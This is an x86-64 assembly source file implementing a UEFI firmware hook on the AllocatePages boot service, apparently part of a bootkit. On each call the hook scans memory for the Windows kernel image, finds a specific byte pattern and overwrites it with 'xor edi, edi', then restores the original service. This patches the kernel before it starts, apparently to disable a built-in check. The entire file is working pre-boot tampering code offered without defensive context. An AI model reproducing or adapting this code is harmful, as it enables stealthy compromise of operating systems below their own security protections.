.CODE

ALIGN 1

EXTERN AllocatePages:QWORD
EXTERN BootServices:QWORD

PUBLIC AllocatePagesHook

;
; Purpose:
;
;   Hook routine for AllocatePages.
;   Scans memory on every call to find OS kernel.
;   Once found, searches for a pattern and applies a patch.
;
AllocatePagesHook PROC
	; Save arguments
    push    rcx
	push    rdx
	push    r8
	push    r9

    ; Set start address to first 2MB page 
	mov     rax, 0200000h

next_page:
    ; Is scan reached limit?
    cmp     rax, 010000000h
    ; Yes? Go to finish
    jae     finish
    
    ; Have we reached some image?
    cmp     word ptr [rax], 5A4Dh
    ; Yes? Go to found dos
    je      found_image         

next_iter:
    ; Step to the next 2MB page
    add     rax, 0200000h
    jmp     next_page

found_image:
    ; Get NT headers
    mov     ecx, dword ptr [rax+3Ch]
    mov     rdx, rax
    add     rdx, rcx

found_pe:
    ; rax = base address
    ; rdx = NT headers

    ; Get Export Directory 
    add     rdx, 018h
    mov     ecx, [rdx+070h]
    ; Does export directory exist?
    test    ecx, ecx
    ; No? Not our target, skip
    jz      next_iter

    ; Calculate Export Directory address
    add     rcx, rax
    ; Get Name string relative address
    mov     edx, [rcx+0Ch]
    ; Get Name string address
    add     rdx, rax
    ; Read first 4 bytes of Name string
    mov     r8d, [rdx]
    ; Does it starts with 'ntos' LE?
    cmp     r8d, 0736F746Eh
    ; No? It's not our target, skip
    jne     next_iter

found_ntoskrnl:
    ; Is it our pattern?
    cmp     byte ptr [rax], 74h
    jnz     next
    cmp     byte ptr [rax+1], 2
    jnz     next
    cmp     byte ptr [rax+2], 8Bh
    jnz     next
    cmp     byte ptr [rax+3], 3Ah
    ; Yes? Go to patch
	jz      patch

next:
	; Step to the next byte
    add     rax, 1           
    jmp     found_ntoskrnl

patch:
    ; Patch with xor edi, edi
    mov     word ptr [rax+2], 0FF31h

restore:
    ; Restore the hook
    mov     rcx, BootServices
    mov     rax, AllocatePages
    mov     [rcx+28h], rax

finish:
	; Restore arguments
	pop     r9
	pop     r8
	pop     rdx
	pop     rcx

    ; Jump to AllocatePages
	mov     rax, [AllocatePages]
	jmp     rax
AllocatePagesHook ENDP

END

